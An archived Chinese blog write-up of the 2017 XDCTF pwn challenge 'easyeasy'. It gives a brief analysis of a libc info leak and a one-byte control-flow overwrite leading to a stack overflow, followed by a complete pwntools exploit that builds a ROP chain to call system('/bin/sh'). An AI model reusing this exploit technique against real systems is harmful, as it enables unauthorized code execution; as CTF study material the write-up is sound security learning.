---
title: 2017 XDCTF Writeup // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/2017-XDCTF-Pwn-Writeup.html
published_at: '2017-10-08'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 对，就是那个比赛前一天通知比赛，比赛群里踢参赛者的比赛
license: 版权归原作者所有
content_hash: sha256:987c515425adb5fbebd1d448782aaa698784414ac893f08009f2ef429d68f417
---

> **原文标题**：2017 XDCTF Writeup // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/2017-XDCTF-Pwn-Writeup.html>
> **发布日期**：2017-10-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20171009

easyeasy

### 分析

```bash
pwndbg> checksec
[*] '/home/swing/Desktop/CTF-Pwn/xdctf/easyeasy/easyeasy'
    Arch:     amd64-64-little
    RELRO:    No RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
```

[![](./images/01.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/17-xdctf-easyeasy-01)

这个地方可以做info leak
[![](./images/02.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/17-xdctf-eayeasy-02)

[![](./images/03.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/17-xdctf-easyeasy-03.jpg)

[![](./images/04.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/17-xdctf-easyeasy-04.jpg)

[![](./images/05.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/17-xdctf-easyeasy-05.jpg)

[![](./images/06.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/17-xdctf-easyeasy-07.jpg)

当我们触发 目标死亡当那个函数的时候，它会在当前结构体地址+id的地址写入luckynum的最后一位byte
[![](./images/07.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/17-xdctf-easyeasy-08.jpg)
[![](./images/08.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/17-xdctf-easyeasy-09.jpg)
[![](./images/09.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/17-xdctf-easyeasy-10.jpg)
我们可以通过控制最后一个字节，跳转到0x400aaf,
[![](./images/10.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/17-xdctf-easyeasy-12.jpg)
紧接着我们就可以做一次栈溢出了。。。

[![](https://bestwing.me/_image/2017-10-09-20-54-03.jpg)](./_image/2017-10-09-20-54-03.jpg)

构造rop

### exploit 编写

```python
#!/usr/bin/env python
# coding=utf-8

from pwn import *
import time

ip = "127.0.0.1"
port = 8080

if len(sys.argv) > 1:
    debug = True
else:
    debug = False

if debug :
    io = process("./easyeasy")
    context.log_level = 'debug'
    elf = ELF("./easyeasy")
    libc = ELF("./libc.so.6")
    system_offset = libc.symbols['system']
    binsh_offset = next(libc.search("/bin/sh"))
else:
    io = remote(ip,por)
    context.log_level ='debug'

def create(len_weapon,weapon_name):
    io.recvuntil('exit\n')
    io.sendline('1')
    io.recvuntil('name:\n')
    io.sendline(str(len_weapon))
    io.recvuntil('name:\n')
    io.sendline(str(weapon_name))

def shot(target):
    io.recvuntil("exit\n")
    io.sendline("4")
    io.recvuntil("C++\n")
    io.sendline("1")
    io.recvuntil("id:\n")
    io.sendline(str(target))

raw_input("debug")
gdb.attach(io,'break *0x400AA0')
io.recvuntil('Your name :')
io.sendline('A'*7)
io.recvuntil('A'*7+'\n')

libc_base = u64(io.recvn(6).ljust(8,'\x00')) -0x3c3750

log.info("libc_base: %s" % hex(libc_base))
pause()
create(0x100,"AAA")
pause()
shot(0x20)
pause()
for i in range(3):
    io.recvuntil("exit\n")
    io.sendline('4')
    io.recvuntil("C++")
    io.sendline("4")

raw_input("loop 3 over")
io.recvuntil("luckynum:\n")
pause()
io.sendline(str(0xafafafaf))
pause()
payload = "A"*0x10
payload += p64(0x4010b3) #pop rdi ret
payload += p64(libc_base + binsh_offset)
payload += p64(libc_base + system_offset)
pause()
io.sendline(payload)

io.interactive()
```

EOFCHECKSUM_OK
